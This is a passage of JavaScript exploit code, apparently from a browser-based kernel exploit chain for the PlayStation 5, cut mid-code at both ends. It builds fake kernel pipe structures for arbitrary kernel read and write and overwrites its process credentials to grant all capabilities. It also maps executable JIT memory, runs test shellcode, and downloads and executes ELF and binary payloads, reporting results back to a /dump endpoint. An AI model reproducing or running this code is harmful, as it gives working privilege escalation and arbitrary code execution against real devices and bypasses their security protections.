            rpipe: '0x' + rpipe_ptr.toString(16),
            fcred: '0x' + pipe_cred.toString(16),
            pipeBuf: '0x' + pipe_buf.toString(16),
            pipePair: '0x' + pipe_pair.toString(16),
            krReadOk: kr_read_ok,
            krWriteOk: kr_write_ok,
            credCheckOk: cred_check_ok,
            getuid: uid_after,
            ucredUid: ucred_uid,
            readTestQ: '0x' + read_test_q.toString(16),
            lastRdRv: last_read_rv,
            lastWrRv: last_write_rv,
          };
          let postOk = false;
          try {
            const xhr = new XMLHttpRequest();
            xhr.open('POST', `/dump?id=krw_${Date.now()}&kind=result&part=0`, false);
            xhr.send(JSON.stringify(report));
            postOk = true;
          } catch (pe) {
            beacon('K10-POST-ERR', String(pe).slice(0, 80));
          }
          const passV = verdictLabel === 'KERNEL_RW_OK' || verdictLabel.startsWith('P730_STALE_WRITE_OK');
          return { done: true, verdict: verdictLabel, kind: passV ? 'pass' : 'fail' };
        });
      let pending_restore = null;
      const failEarly = (code) => {
        beacon('K10-FAIL-EARLY', code);
        note('FAIL:' + code);
        const dirty = dirty_slots.slice();
        dirty_slots = [];
        tasks.length = task_index + 1;
        if (pending_restore) {
          const pr = pending_restore;
          pending_restore = null;
          tasks.push(writeSlotFastTask(pr.va, pr.fp));
        } else if (active_entry_va && active_sample_q0) {
          tasks.push(writeSlotFastTask(active_entry_va, active_sample_q0));
        }
        if (s4SlotC && s4SlotC !== s4SlotB) tasks.push(writeSlotFastTask(s4SlotC, s4SlotCOrig || pipe_fp));
        for (let i = 0; i < dirty.length; i += 10) tasks.push(makeGpuWriteManyTask(dirty.slice(i, i + 10)));
        tasks.push(makeDisarmTask(), makeReportTask('KRW_FAIL_' + code));
      };
      const buildFakePayload = (stageOff, fakePipeKva, targetKaddr, isWrite, len) => {
        const pipe = stageOff + 0x200;
        for (let i = 0; i < 0x400; i++) stage_raw[stageOff + i] = 0;
        putQ(stageOff + 0x00, fakePipeKva);
        putQ(stageOff + 0x08, pipe_ops);
        putQ(stageOff + 0x10, pipe_cred);
        putU32(stageOff + 0x20, 3);
        putU32(stageOff + 0x24, 3);
        putU32(stageOff + 0x28, 1);
        putU32(pipe + 0x00, isWrite ? 0 : len);
        putU32(pipe + 0x04, isWrite ? 0 : len);
        putU32(pipe + 0x08, 0);
        putU32(pipe + 0x0c, 0x4000);
        putQ(pipe + 0x10, targetKaddr);
        putQ(pipe + 0xe0, fakePipeKva);
        putQ(pipe + 0xe8, pipe_pair);
        putU32(pipe + 0xf0, 0);
        putU32(pipe + 0xf8, 1);
      };
      const krw_krreadtasks = (targetKaddr, len, dstStageOff) => {
        const bufOff = pipe_write_count * 0x400;
        pipe_write_count++;
        const fakeFileKva = pipe_buf + BigInt(bufOff);
        const fakePipeKva = fakeFileKva + 0x200n;
        return [
          batchTask([{ sysno: 4, args: [pipe_wfd, stage.backing + 0x15000, 0x400] }], {
            pre: () => buildFakePayload(0x15000, fakePipeKva, targetKaddr, false, len),
          }),
          writeSlotVaTask(active_entry_va, fakeFileKva),
          jsTask(() => {
            for (let i = 0; i < len; i++) stage_raw[dstStageOff + i] = 0x77;
            return null;
          }),
          sysTask(
            3,
            [hit_fd, stage.backing + dstStageOff, len, 0, 0, 0],
            (t) => {
              last_read_rv = Number(BigInt.asIntN(64, t.result));
            },
            null,
            true,
            1,
          ),
        ];
      };
      const krw_krwritetasks = (targetKaddr, srcStageOff, len) => {
        const bufOff = pipe_write_count * 0x400;
        pipe_write_count++;
        const fakeFileKva = pipe_buf + BigInt(bufOff);
        const fakePipeKva = fakeFileKva + 0x200n;
        return [
          batchTask([{ sysno: 4, args: [pipe_wfd, stage.backing + 0x15000, 0x400] }], {
            pre: () => buildFakePayload(0x15000, fakePipeKva, targetKaddr, true, len),
          }),
          writeSlotVaTask(active_entry_va, fakeFileKva),
          sysTask(
            4,
            [hit_fd, stage.backing + srcStageOff, len, 0, 0, 0],
            (t) => {
              last_write_rv = Number(BigInt.asIntN(64, t.result));
            },
            null,
            true,
            1,
          ),
        ];
      };
      const leakWordTasks = (P, cb) => [
        writeSlotVaTask(active_entry_va, P - 0x24n),
        sysTask(
          92,
          [hit_fd, 3, 0],
          (t) => {
            if (!t.ok) {
              leak_cap_ok = false;
              return;
            }
            cb(Number(t.result & 0xffffffffn) >>> 0);
          },
          null,
          false,
          3,
        ),
      ];
      const leakPtrRobustTasks = (P, cb, label, attempt) => {
        attempt = attempt || 0;
        const capRetry = () => {
          if (attempt < 2) {
            note(`LEAK_CAP retry ${attempt + 1}/2 ${label}`);
            tasks.splice(task_index + 1, 0, ...leakPtrRobustTasks(P, cb, label, attempt + 1));
          } else failEarly('LEAK_CAP_MISS');
        };
        leak_cap_ok = true;
        let hiRaw = 0;
        const tHi = leakWordTasks(P + 3n, (w) => {
          hiRaw = w;
        });
        tHi.push(
          jsTask(() => {
            if (active_entry_va === 0) return null;
            if (!leak_cap_ok) {
              capRetry();
              return null;
            }
            const hiDec = krw_dec(hiRaw);
            const hp3 = hiDec & 0xff;
            const high32 =
              (0xff000000 |
                (((hiDec >>> 24) & 0xff) << 16) |
                (((hiDec >>> 16) & 0xff) << 8) |
                ((hiDec >>> 8) & 0xff)) >>>
              0;
            if (high32 !== 0xffffffff && high32 !== 0) {
              let loRaw = 0;
              tasks.splice(
                task_index + 1,
                0,
                ...leakWordTasks(P, (w) => {
                  loRaw = w;
                }),
                jsTask(() => {
                  if (active_entry_va === 0) return null;
                  if (!leak_cap_ok) {
                    capRetry();
                    return null;
                  }
                  const lo = krw_decptrlow(loRaw);
                  const h3 = krw_dechigh3(hiRaw, (lo >>> 24) & 0xff);
                  const ptr = joinPtr(lo, h3);
                  cb(ptr);
                  note(
                    `${label}=0x${ptr.toString(16)} (mode=aligned hiRaw=0x${hiRaw.toString(16)} loRaw=0x${loRaw.toString(16)})`,
                  );
                  return null;
                }),
              );
            } else if (high32 === 0xffffffff && hiDec !== 0xffffffff) {
              let shRaw = 0;
              tasks.splice(
                task_index + 1,
                0,
                ...leakWordTasks(P - 1n, (w) => {
                  shRaw = w;
                }),
                jsTask(() => {
                  if (active_entry_va === 0) return null;
                  if (!leak_cap_ok) {
                    capRetry();
                    return null;
                  }
                  const sh = krw_dec(shRaw);
                  const s0 = (sh >>> 8) & 0xff,
                    s1 = (sh >>> 16) & 0xff,
                    s2 = (sh >>> 24) & 0xff;
                  const loSyn = (s0 | (s1 << 8) | (s2 << 16) | (hp3 << 24)) >>> 0;
                  const ptr = joinPtr(loSyn, hiDec);
                  cb(ptr);
                  note(
                    `${label}=0x${ptr.toString(16)} (mode=shifted hiRaw=0x${hiRaw.toString(16)} shRaw=0x${shRaw.toString(16)})`,
                  );
                  return null;
                }),
              );
            } else {
              note(`${label} UNSAFE hiDec=0x${hiDec.toString(16)}`);
              cb(0n);
            }
            return null;
          }),
        );
        return tHi;
      };
      const s4BufA = 0x15400,
        s4WrSrc = 0x15b00,
        s4SfPageBuf = 0x14000;
      let s4RootOk = false,
        s4SfOk = false,
        s4SbOk = false,
        ourUcredGlobal = 0n;
      let krwInfo = null,
        s4StepOut = null;
      let s4OpsSinceDrain = 6;
      const s4u32 = (b, o) => (b[o] | (b[o + 1] << 8) | (b[o + 2] << 16) | (b[o + 3] << 24)) >>> 0;
      const s4u64 = (b, o) => {
        const dv = new DataView(b.buffer, b.byteOffset, b.byteLength);
        return dv.getBigUint64(o, true);
      };
      const s4qBytes = (vals) => {
        const a = new Uint8Array(vals.length * 8);
        const dv = new DataView(a.buffer);
        for (let i = 0; i < vals.length; i++) dv.setBigUint64(i * 8, BigInt(vals[i]), true);
        return a;
      };
      const s4bytesEq = (a, b) => {
        if (a.length !== b.length) return false;
        for (let i = 0; i < a.length; i++) if (a[i] !== b[i]) return false;
        return true;
      };
      const s4all77 = (b) => {
        for (let i = 0; i < b.length; i++) if (b[i] !== 0x77) return false;
        return true;
      };
      const s4Snap = (tag) => {
        try {
          note('S4 snap ' + tag);
          if (krwInfo) krwInfo.lastSnap = tag;
          const sx = new XMLHttpRequest();
          sx.open('POST', '/dump?id=s4live&kind=result&part=0', false);
          sx.send(JSON.stringify({ label: tag, rootOk: s4RootOk, sfOk: s4SfOk, sbOk: s4SbOk, s4: krwInfo }));
        } catch (_) {}
      };
      const s4DmaPageTask = (srcVa, dstVa, byteLen) => {
        const t = batchTask([], {});
        t.pre = () => {
          const cmdP = 0x600000000;
          putU32(0x10000, 0xc0055002);
          putU32(0x10004, 0x8c00c000);
          putU32(0x10008, srcVa % 4294967296);
          putU32(0x1000c, Math.floor(srcVa / 4294967296));
          putU32(0x10010, dstVa % 4294967296);
          putU32(0x10014, Math.floor(dstVa / 4294967296));
          putU32(0x10018, byteLen);
          putU32(0x15900, 0xc0023f00);
          putU32(0x15904, cmdP % 4294967296);
          putU32(0x15908, Math.floor(cmdP / 4294967296));
          putU32(0x1590c, 7);
          putU32(0x15940, 0);
          putU32(0x15944, 1);
          putQ(0x15948, stage.backing + 0x15900);
          t.ops = [
            { fn: ctxMemcpyAddr, args: [cmdP, stage.backing + 0x10000, 0x1c] },
            { sysno: 54, args: [gc_fd, 0xc0108102, stage.backing + 0x15940, 0, 0, 0] },
            { sysno: 240, args: [stage.backing + 0xda80, 0, 0, 0, 0, 0] },
            { sysno: 240, args: [stage.backing + 0xda80, 0, 0, 0, 0, 0] },
          ];
        };
        return t;
      };
      function* s4DrainIfNeeded(force) {
        if (force || s4OpsSinceDrain >= 6) {
          yield [batchTask([{ sysno: 3, args: [pipe_rfd, scratch_addr + 0x40000, 0x10000, 0, 0, 0] }])];
          yield [
            jsTask(() => {
              pipe_write_count = 0;
              s4OpsSinceDrain = 0;
              return null;
            }),
          ];
        }
      }
      function* s4RawRead(kaddr, len, dstOff) {
        yield* s4DrainIfNeeded(false);
        const bufOff = pipe_write_count * 0x400;
        pipe_write_count++;
        s4OpsSinceDrain++;
        const fakeFileKva = pipe_buf + BigInt(bufOff);
        const fakePipeKva = fakeFileKva + 0x200n;
        const r = yield [
          batchTask([{ sysno: 4, args: [pipe_wfd, stage.backing + 0x15000, 0x400] }], {
            pre: () => buildFakePayload(0x15000, fakePipeKva, kaddr, false, len),
          }),
          writeSlotFastTask(active_entry_va, fakeFileKva),
          jsTask(() => {
            for (let i = 0; i < len; i++) stage_raw[dstOff + i] = 0x77;
            return null;
          }),
          batchTask([{ sysno: 3, args: [hit_fd, stage.backing + dstOff, len, 0, 0, 0] }]),
          jsTask(() => {
            const b = new Uint8Array(len);
            for (let i = 0; i < len; i++) b[i] = stage_raw[dstOff + i];
            s4StepOut = { bytes: b, all77: s4all77(b) };
            return null;
          }),
        ];
        return r;
      }
      function* s4RawWrite(kaddr, arr) {
        yield* s4DrainIfNeeded(false);
        const bufOff = pipe_write_count * 0x400;
        pipe_write_count++;
        s4OpsSinceDrain++;
        const fakeFileKva = pipe_buf + BigInt(bufOff);
        const fakePipeKva = fakeFileKva + 0x200n;
        const r = yield [
          batchTask([{ sysno: 4, args: [pipe_wfd, stage.backing + 0x15000, 0x400] }], {
            pre: () => buildFakePayload(0x15000, fakePipeKva, kaddr, true, arr.length),
          }),
          writeSlotFastTask(active_entry_va, fakeFileKva),
          jsTask(() => {
            for (let i = 0; i < arr.length; i++) stage_raw[s4WrSrc + i] = arr[i];
            return null;
          }),
          batchTask([{ sysno: 4, args: [hit_fd, stage.backing + s4WrSrc, arr.length, 0, 0, 0] }]),
          jsTask(() => {
            s4StepOut = { ok: true };
            return null;
          }),
        ];
        return r;
      }
      function* s4ReadVer(kaddr, len, dstOff, pred) {
        for (let att = 0; att < 3; att++) {
          const r = yield* s4RawRead(kaddr, len, dstOff);
          if (r && !r.all77 && (!pred || pred(r.bytes))) return r;
        }
        return null;
      }
      function* s4WriteVer(kaddr, arr) {
        for (let att = 0; att < 3; att++) {
          yield* s4RawWrite(kaddr, arr);
          const r = yield* s4RawRead(kaddr, arr.length, s4BufA);
          if (r && !r.all77 && s4bytesEq(r.bytes, arr)) return true;
        }
        return false;
      }
      let s4StepOutTmp = null;
      function* s4SysVal(sysno, args, minF) {
        for (let att = 0; att < 5; att++) {
          s4StepOutTmp = null;
          yield [
            sysTask(
              sysno,
              args,
              (t) => {
                s4StepOutTmp = { ok: t.ok, val: Number(BigInt.asIntN(64, t.result)) };
              },
              null,
              false,
              minF || 3,
            ),
          ];
          if (s4StepOutTmp && s4StepOutTmp.ok) return s4StepOutTmp.val;
          yield [batchTask([{ sysno: 240, args: [stage.backing + 0xda80, 0, 0, 0, 0, 0] }])];
        }
        throw new Error('SYS_CAP_FAIL_' + sysno);
      }
      let s5LastCall = null,
        s5JitshmOk = false;
      const S5_RX_VA = 0x650000000,
        S5_RW_VA = 0x650010000,
        S5_MARK_OFF = 0x15e00;
      const s5CallSys = function* (sysno, args, minF) {
        for (let att = 0; att < 3; att++) {
          s5LastCall = null;
          yield [
            sysTask(
              sysno,
              args,
              (t) => {
                s5LastCall = { ok: t.ok, val: Number(BigInt.asIntN(64, t.result)) };
              },
              null,
              false,
              minF || 3,
            ),
          ];
          if (s5LastCall && s5LastCall.ok) return s5LastCall.val;
          yield [batchTask([{ sysno: 240, args: [stage.backing + 0xda80, 0, 0, 0, 0, 0] }])];
        }
        return -1;
      };
      function* s5CheckFdValid(fd) {
        if (!(fd >= 3 && fd < 4090)) return false;
        const fl = yield* s5CallSys(92, [fd, 1, 0, 0, 0, 0], 2);
        return fl !== 9;
      }
      let s5MmapFirst = null;
      function* s5MmapJitVa(fd, prot) {
        for (let att = 0; att < 4; att++) {
          s5MmapFirst = null;
          yield [
            sysTask(
              477,
              [0, 0x4000, prot, 1, fd, 0],
              (t) => {
                if (t.ok) s5MmapFirst = Number(BigInt.asUintN(64, t.result));
              },
              null,
              false,
              3,
            ),
          ];
          if (
            s5MmapFirst &&
            s5MmapFirst > 0x100000000 &&
            s5MmapFirst < 0x800000000000 &&
            s5MmapFirst % 4096 === 0
          )
            return s5MmapFirst;
          yield [batchTask([{ sysno: 240, args: [stage.backing + 0xda80, 0, 0, 0, 0, 0] }])];
        }
        return 0;
      }
      function* s5TryJit(s5info, tag) {
        const f1 = yield* s5CallSys(533, [0, 0x4000, 7, 0, 0, 0], 3);
        const ok1 = yield* s5CheckFdValid(f1);
        s5info['fd533_' + tag] = f1;
        s5info['ok533_' + tag] = ok1;
        s4Snap('s5 after 533 ' + tag + ' fd=' + f1 + ' ok=' + ok1);
        if (!ok1) return false;
        const f2 = yield* s5CallSys(534, [f1, 3, 0, 0, 0, 0], 3);
        const ok2 = yield* s5CheckFdValid(f2);
        s5info['fd534_' + tag] = f2;
        s5info['ok534_' + tag] = ok2;
        s4Snap('s5 after 534 ' + tag + ' alias=' + f2 + ' ok=' + ok2);
        if (!ok2) return false;

        const rxVa = yield* s5MmapJitVa(f1, 5);
        const rwVa = yield* s5MmapJitVa(f2, 3);
        s5info['rxVa_' + tag] = '0x' + rxVa.toString(16);
        s5info['rwVa_' + tag] = '0x' + rwVa.toString(16);
        if (!rxVa || !rwVa) {
          s4Snap('s5 mmap call failed ' + tag);
          return false;
        }
        yield [
          jsTask(() => {
            for (let i = 0; i < 16; i++) {
              stage_raw[0xdb50 + i] = 0x55;
              stage_raw[0xdb60 + i] = 0x55;
            }
            return null;
          }),
        ];
        yield [
          batchTask([
            { sysno: 78, args: [rxVa, 0x4000, stage.backing + 0xdb50, 0, 0, 0] },
            { sysno: 78, args: [rwVa, 0x4000, stage.backing + 0xdb60, 0, 0, 0] },
          ]),
        ];
        const rxMapped = stage_raw[0xdb50] === 1,
          rwMapped = stage_raw[0xdb60] === 1;
        s5info['rxMapped_' + tag] = rxMapped;
        s5info['rwMapped_' + tag] = rwMapped;
        s4Snap('s5 running exec proof ' + tag);

        const scBytes = [0x48, 0xb8, 0x88, 0x77, 0x66, 0x55, 0x44, 0x33, 0x22, 0x11, 0x48, 0x89, 0x07, 0xc3];
        yield [
          jsTask(() => {
            for (let i = 0; i < 0x40; i++) stage_raw[0x15e40 + i] = 0;
            for (let i = 0; i < scBytes.length; i++) stage_raw[0x15e40 + i] = scBytes[i];
            putQ(S5_MARK_OFF, 0n);
            return null;
          }),
        ];
        yield [
          batchTask([
            { fn: ctxMemcpyAddr, args: [rwVa, stage.backing + 0x15e40, scBytes.length] },
            { fn: rxVa, args: [stage.backing + S5_MARK_OFF] },
          ]),
        ];
        const gotMark = q64at(S5_MARK_OFF);
        s5info['marker_' + tag] = '0x' + gotMark.toString(16);
        s5info['execOk_' + tag] = gotMark === 0x1122334455667788n;
        s4Snap('s5 exec proof ' + tag + ' marker=0x' + gotMark.toString(16));
        return gotMark === 0x1122334455667788n;
      }
      function* s5Program(parentInfo) {
        const s5info = {};
        parentInfo.s5 = s5info;
        s5JitshmOk = false;
        s4Snap('s5 start uid-check');
        s5JitshmOk = yield* s5TryJit(s5info, 'root');
        if (s5JitshmOk) return true;

        s5info.escalatedAttr = true;
        const atR = yield* s4ReadVer(ourUcredGlobal + 0x80n, 4, s4BufA);
        if (atR) {
          const ab = new Uint8Array(atR.bytes);
          ab[2] |= 0x80;
          ab[3] |= 0x80;
          s5info.attrPatched = yield* s4WriteVer(ourUcredGlobal + 0x80n, ab);
        }
        s4Snap('s5 attr step done');
        s5JitshmOk = yield* s5TryJit(s5info, 'attr');
        if (s5JitshmOk) return true;

        s5info.escalatedCaps = true;
        const capOk = yield* s4WriteVer(
          ourUcredGlobal + 0x60n,
          s4qBytes([0xffffffffffffffffn, 0xffffffffffffffffn]),
        );
        s5info.capsPatched = capOk;
        s4Snap('s5 caps step done');
        s5JitshmOk = yield* s5TryJit(s5info, 'caps');
        if (s5JitshmOk) return true;

        s5info.escalatedAuth = true;
        const authOk = yield* s4WriteVer(ourUcredGlobal + 0x58n, s4qBytes([0x4800000000000007n]));
        s5info.authPatched = authOk;
        s4Snap('s5 auth step done');
        s5JitshmOk = yield* s5TryJit(s5info, 'auth');
        return s5JitshmOk;
      }
      let s6ServerOk = false;
      function* s6SysSingle(sysno, args) {
        for (let att = 0; att < 4; att++) {
          let out = { ok: false, val: 0n };
          yield [
            sysTask(
              sysno,
              args,
              (t) => {
                out.ok = t.ok;
                out.val = BigInt.asIntN(64, t.result);
              },
              null,
              true,
              1,
            ),
          ];
          if (out.ok) return out.val;
        }
        return -1n;
      }
      function* s6MmapJitSize(fd, prot, size) {
        for (let att = 0; att < 4; att++) {
          const gotVa = Number(BigInt.asUintN(64, yield* s6SysSingle(477, [0, size, prot, 1, fd, 0])));
          if (gotVa && gotVa > 0x100000000 && gotVa < 0x800000000000 && gotVa % 0x4000 === 0) return gotVa;
          yield [batchTask([{ sysno: 240, args: [stage.backing + 0xda80, 0, 0, 0, 0, 0] }])];
        }
        return 0;
      }
      function* s6Program(parentInfo) {
        const s6info = {};
        parentInfo.s6 = s6info;
        s6ServerOk = false;
        window.__ps5RunblockInit = null;

        let elfBytes = null;
        try {
          const xhr = new XMLHttpRequest();
          xhr.open('GET', '/payloads/s6_test.elf', false);
          xhr.overrideMimeType('text/plain; charset=x-user-defined');
          xhr.send(null);
          const txt = xhr.responseText || '';
          s6info.xhrStatus = xhr.status;
          s6info.rawLen = txt.length;
          if (xhr.status === 200 && txt.length > 0x100) {
            const u = new Uint8Array(txt.length);
            for (let i = 0; i < txt.length; i++) {
              const c = txt.charCodeAt(i);
              u[i] = c >= 0xf780 ? c - 0xf780 + 0x80 : c & 0xff;
            }
            elfBytes = u;
          }
        } catch (fe) {
          s6info.fetchErr = String(fe).slice(0, 80);
        }
        if (
          !elfBytes ||
          elfBytes[0] !== 0x7f ||
          elfBytes[1] !== 0x45 ||
          elfBytes[2] !== 0x4c ||
          elfBytes[3] !== 0x46
        ) {
          s4Snap('s6 ELF fetch bad');
          return false;
        }

        const dv = new DataView(elfBytes.buffer, elfBytes.byteOffset, elfBytes.byteLength);
        const eEntry = Number(dv.getBigUint64(24, true)),
          phoff = Number(dv.getBigUint64(32, true));
        const phentsize = dv.getUint16(54, true),
          phnum = dv.getUint16(56, true);
        let minV = Infinity,
          maxV = 0;
        const segs = [];
        for (let i = 0; i < phnum; i++) {
          const o = phoff + i * phentsize;
          if (dv.getUint32(o, true) !== 1) continue;
          const pOff = Number(dv.getBigUint64(o + 8, true)),
            va = Number(dv.getBigUint64(o + 16, true));
          const fsz = Number(dv.getBigUint64(o + 32, true)),
            msz = Number(dv.getBigUint64(o + 40, true));
          if (va < minV) minV = va;
          if (va + msz > maxV) maxV = va + msz;
          segs.push({ pOff, va, fsz, msz });
        }
        if (!segs.length || !isFinite(minV) || maxV <= minV) {
          s4Snap('s6 ELF phdr bad');
          return false;
        }
        const minPage = Math.floor(minV / 0x4000) * 0x4000;
        const imgEnd = Math.ceil((maxV - minPage) / 0x4000) * 0x4000;
        const mapSz = Math.max(0x8000, imgEnd + 0x4000);
        const outRel = mapSz - 0x4000;
        s6info.eEntry = eEntry;
        s6info.minPage = minPage;
        s6info.mapSz = mapSz;

        const jf = Number(yield* s6SysSingle(533, [0, mapSz, 7, 0, 0, 0]));
        const okJf = jf > 2 && jf < 4090;
        const af = okJf ? Number(yield* s6SysSingle(534, [jf, 3, 0, 0, 0, 0])) : -1;
        const okAf = af > 2 && af < 4090;
        s6info.jf = jf;
        s6info.af = af;
        s6info.okJf = okJf;
        s6info.okAf = okAf;
        if (!okJf || !okAf) {
          s4Snap('s6 jitshm fd fail');
          return false;
        }

        const rxVa = yield* s6MmapJitSize(jf, 5, mapSz);
        const rwVa = yield* s6MmapJitSize(af, 3, mapSz);
        s6info.rxVa = '0x' + rxVa.toString(16);
        s6info.rwVa = '0x' + rwVa.toString(16);
        if (!rxVa || !rwVa) {
          s4Snap('s6 mmap fail');
          return false;
        }

        for (const sg of segs) {
          let done = 0;
          while (done < sg.fsz) {
            const clen = Math.min(0x1000, sg.fsz - done);
            const srcOff = sg.pOff + done,
              dstRel = sg.va - minPage + done;
            yield [
              jsTask(() => {
                for (let k = 0; k < clen; k++) stage_raw[0x14000 + k] = elfBytes[srcOff + k];
                return null;
              }),
              batchTask([{ fn: ctxMemcpyAddr, args: [rwVa + dstRel, stage.backing + 0x14000, clen] }]),
            ];
            done += clen;
          }
          if (sg.msz > sg.fsz) {
            yield [
              batchTask([
                { fn: ctxMemsetAddr, args: [rwVa + (sg.va - minPage) + sg.fsz, 0, sg.msz - sg.fsz] },
              ]),
            ];
          }
        }

        const outVa = rwVa + outRel;
        yield [
          jsTask(() => {
            putQ(0x14000, BigInt(ctxTramp));
            putQ(0x14008, BigInt(ctxLkb + 0x1ba50));
            putQ(0x14010, BigInt(ctxLkb + 0x49a0));
            putQ(0x14018, BigInt(outVa + 0x100));
            putQ(0x14020, 0x2800n);
            putQ(0x14028, 0n);
            putQ(0x14030, 0n);
            putQ(0x14038, 1n);
            putQ(0x14040, 0x5336444c00000001n);
            putQ(0x14048, BigInt(outVa + 0x3000));
            putQ(0x14050, 0n);
            return null;
          }),
          batchTask([{ fn: ctxMemcpyAddr, args: [outVa, stage.backing + 0x14000, 88] }]),
        ];

        const entryAddr = rxVa + (eEntry - minPage);
        s6info.entryAddr = '0x' + entryAddr.toString(16);
        yield [
          jsTask(() => {
            s4Snap('s6 JS ELF calling entry');
            return null;
          }),
        ];
        yield [batchTask([{ fn: entryAddr, args: [outVa] }])];

        let initRes = 0n,
          initOutLen = 0,
          initRc = -1;
        yield [batchTask([{ fn: ctxMemcpyAddr, args: [stage.backing + 0x14000, outVa, 0x100] }])];
        yield [
          jsTask(() => {
            initOutLen = Number(q64at(0x14028));
            initRc = Number(BigInt.asIntN(64, q64at(0x14030)));
            initRes = q64at(0x14050);
            return null;
          }),
        ];
        if (initOutLen > 0 && initOutLen <= 0x2800) {
          yield [
            batchTask([{ fn: ctxMemcpyAddr, args: [stage.backing + 0x14000, outVa + 0x100, initOutLen] }]),
            jsTask(() => {
              let txt = '';
              for (let i = 0; i < initOutLen; i++) txt += String.fromCharCode(stage_raw[0x14000 + i]);
              s6info.text = txt;
              return null;
            }),
          ];
        }
        s6info.retValHex = '0x' + initRes.toString(16);
        s6info.resultCode = initRc;
        s6ServerOk = initRc === 0 && initRes === 0xc0ffee123456789n;

        if (s6ServerOk) {
          try {
            const rx = new XMLHttpRequest();
            rx.open('GET', '/payloads/runblock.bin', false);
            rx.overrideMimeType('text/plain; charset=x-user-defined');
            rx.send(null);
            const rtxt = rx.responseText || '';
            const rbU8 = new Uint8Array(rtxt.length);
            for (let i = 0; i < rtxt.length; i++) {
              const c = rtxt.charCodeAt(i);
              rbU8[i] = c >= 0xf780 ? c - 0xf780 + 0x80 : c & 0xff;
            }
            const rtJf = Number(yield* s6SysSingle(533, [0, 0x4000, 7, 0, 0, 0]));
            const rtAf = rtJf > 2 ? Number(yield* s6SysSingle(534, [rtJf, 3, 0, 0, 0, 0])) : -1;
            const rtRx = rtJf > 2 && rtAf > 2 ? yield* s6MmapJitSize(rtJf, 5, 0x4000) : 0;
            const rtRw = rtRx ? yield* s6MmapJitSize(rtAf, 3, 0x4000) : 0;
            if (rtRx && rtRw && rbU8.length >= 32 && rbU8.length <= 0x1000) {
              yield [
                jsTask(() => {
                  for (let k = 0; k < rbU8.length; k++) stage_raw[0x14000 + k] = rbU8[k];
                  return null;
                }),
                batchTask([{ fn: ctxMemcpyAddr, args: [rtRw, stage.backing + 0x14000, rbU8.length] }]),
              ];
              const ctrlVa = Number(yield* s6SysSingle(477, [0, 0x10000, 3, 0x1002, -1, 0]));
              if (ctrlVa > 0x100000000 && ctrlVa < 0x800000000000) {
                window.__ps5RunblockInit = { runBlockAddr: rtRx, ctrlVa, rtJf, rtAf };
                s6info.runblockOk = true;
                s6info.runblockAddr = '0x' + rtRx.toString(16);
              }
            }
            if (!window.__ps5RunblockInit) s6info.runblockOk = false;
          } catch (rbe) {
            s6info.runblockErr = String(rbe).slice(0, 100);
            s6info.runblockOk = false;
          }
        }

        s4Snap('s6 JS ELF done ok=' + s6ServerOk + ' rb=' + !!window.__ps5RunblockInit);
        return s6ServerOk && !!window.__ps5RunblockInit;
      }
      function buildLoaderBridge(runBlockAddr, ctrlVa) {
        const runTasksSync = (tasks) => {
          if (!tasks || !tasks.length) return;
          tasks.length = 0;
          task_index = 0;
          for (const t of tasks) tasks.push(t);
          let steps = 0;
          const t0 = Date.now();
          try {
            while (task_index < tasks.length) {
              if (++steps > 20000 || Date.now() - t0 > 20000) throw new Error('bridge pump timeout');
              time_aborted = false;
              start_ms = Date.now();
              const kr = runner.pre();
              stage_write64(stage_view, wOff + 8, kr.wArg);
              stage_write64(stage_view, wOff + 16, kr.wFn);
              triggerK1(kr.wArg, kr.wFn);
              const post = runner.post();
              if (post && post.done) break;
            }
          } finally {
            tasks.length = 0;
            task_index = 0;
          }
        };

        const bridge = {
          ctxTramp,
          ctxLkb,
          runBlockAddr,
          ctrlVa,
          sysOne: (sysno, args) => {
            const a = args || [];
            putQ(0x14000, BigInt(bridge.ctxTramp));
            for (let i = 0; i < 6; i++) putQ(0x14008 + i * 8, BigInt(a[i] !== undefined ? a[i] : 0));
            putQ(0x14038, 0n);
            putQ(0x14040, BigInt(sysno));
            runTasksSync([
              batchTask([
                { fn: ctxMemcpyAddr, args: [bridge.ctrlVa, stage.backing + 0x14000, 72] },
                { fn: bridge.runBlockAddr, args: [bridge.ctrlVa] },
                { fn: ctxMemcpyAddr, args: [stage.backing + 0x14800, bridge.ctrlVa + 0x38, 8] },
              ]),
            ]);
            return BigInt.asIntN(64, q64at(0x14800));
          },
          callFn: (fnAddr, args) => {
            runTasksSync([batchTask([{ fn: fnAddr, args: (args || []).map((x) => BigInt(x)) }])]);
          },
          memsetUser: (ptr, val, len) => {
            runTasksSync([batchTask([{ fn: ctxMemsetAddr, args: [ptr, val, len] }])]);
          },
          copyToUser: (dst, u8) => {
            const tasks = [];
            let off = 0;
            while (off < u8.length) {
              const c0 = Math.min(0x1000, u8.length - off);
              const c1 = Math.min(0x1000, u8.length - off - c0);
              tasks.push([
                jsTask(() => {
                  for (let i = 0; i < c0; i++) stage_raw[0x14000 + i] = u8[off + i];
                  for (let i = 0; i < c1; i++) stage_raw[0x15000 + i] = u8[off + 0x1000 + i];
                  return null;
                }),
                batchTask([
                  { fn: ctxMemcpyAddr, args: [dst + off, stage.backing + 0x14000, c0] },
                  ...(c1
                    ? [{ fn: ctxMemcpyAddr, args: [dst + off + 0x1000, stage.backing + 0x15000, c1] }]
                    : []),
                ]),
              ]);
              off += c0 + c1;
            }
            const flat = [];
            for (const pair of tasks) flat.push(pair[0], pair[1]);
            runTasksSync(flat);
          },
          copyFromUser: (src, len) => {
            const out = new Uint8Array(len);
            let off = 0;
            while (off < len) {
              const c0 = Math.min(0x1000, len - off);
              const c1 = Math.min(0x1000, len - off - c0);
              const ops = [{ fn: ctxMemcpyAddr, args: [stage.backing + 0x14000, src + off, c0] }];
              if (c1)
                ops.push({ fn: ctxMemcpyAddr, args: [stage.backing + 0x15000, src + off + 0x1000, c1] });
              const o0 = off,
                l0 = c0,
                l1 = c1;
              runTasksSync([
                batchTask(ops),
                jsTask(() => {
                  for (let i = 0; i < l0; i++) out[o0 + i] = stage_raw[0x14000 + i];
                  for (let i = 0; i < l1; i++) out[o0 + 0x1000 + i] = stage_raw[0x15000 + i];
                  return null;
                }),
              ]);
              off += c0 + c1;
            }
            return out;
          },
          notify: (text) => {
            runTasksSync([s6NotifyTask(text)]);
          },
        };
        return bridge;
      }
      const s6NotifyTask = (txt) =>
        batchTask([{ fn: ctxLkb + 0x49a0, args: [0, stage.backing + 0x14000, 0xc30, 0] }], {
          pre: () => {
            for (let i = 0; i < 0xc30; i++) stage_raw[0x14000 + i] = 0;
            const dv2 = new DataView(stage_raw.buffer);
            dv2.setUint32(0x14000 + 0x10, 0xffffffff, true);
